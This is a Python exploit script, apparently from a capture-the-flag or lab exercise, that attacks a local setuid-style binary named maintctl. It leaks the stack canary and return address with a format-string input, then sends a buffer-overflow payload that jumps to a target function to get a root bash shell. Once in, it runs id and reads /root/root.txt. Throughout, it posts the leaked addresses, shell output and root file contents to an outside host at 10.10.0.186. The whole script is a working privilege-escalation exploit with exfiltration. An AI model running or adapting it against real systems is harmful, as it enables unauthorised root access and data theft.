#!/usr/bin/env python3
import os, pty, struct, time, subprocess, urllib.request, re, tty, termios

def post(tag, data):
    try:
        urllib.request.urlopen("http://10.10.0.186:8898/" + tag, data=data.encode(), timeout=5)
    except Exception:
        pass

master, slave = pty.openpty()
tty.setraw(master, termios.TCSANOW)
p = subprocess.Popen(["/usr/local/bin/maintctl"], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
time.sleep(0.4)

os.write(master, b"X%23$p.%25$p\n")
buf = b""
deadline = time.time() + 8
while b"Maintenance note:" not in buf and time.time() < deadline:
    try:
        buf += os.read(master, 4096)
    except OSError:
        break
m = re.search(rb"X(0x[0-9a-f]+)\.(0x[0-9a-f]+)", buf)
if not m:
    post("fail", "NO LEAK")
    raise SystemExit(1)
canary = int(m.group(1), 16); ret = int(m.group(2), 16)
base = ret - 0x131f; target = base + 0x11b9
post("leak", f"canary={hex(canary)} base={hex(base)} target={hex(target)}")

payload = b"A" * 0x48 + struct.pack("<Q", canary) + b"B" * 8 + struct.pack("<Q", target) + b"\n"
os.write(master, payload)
# wait for the bash prompt
buf = b""
deadline = time.time() + 8
while b"bash" not in buf and time.time() < deadline:
    try:
        buf += os.read(master, 4096)
    except OSError:
        break
post("shell", buf.decode(errors="replace")[-400:])
time.sleep(0.5)
os.write(master, b"echo ROOTCHECK; id; cat /root/root.txt; echo DONE\n")
out = b""
deadline = time.time() + 8
while b"DONE" not in out and time.time() < deadline:
    try:
        d = os.read(master, 4096)
        if not d: break
        out += d
    except OSError:
        break
post("root", out.decode(errors="replace"))
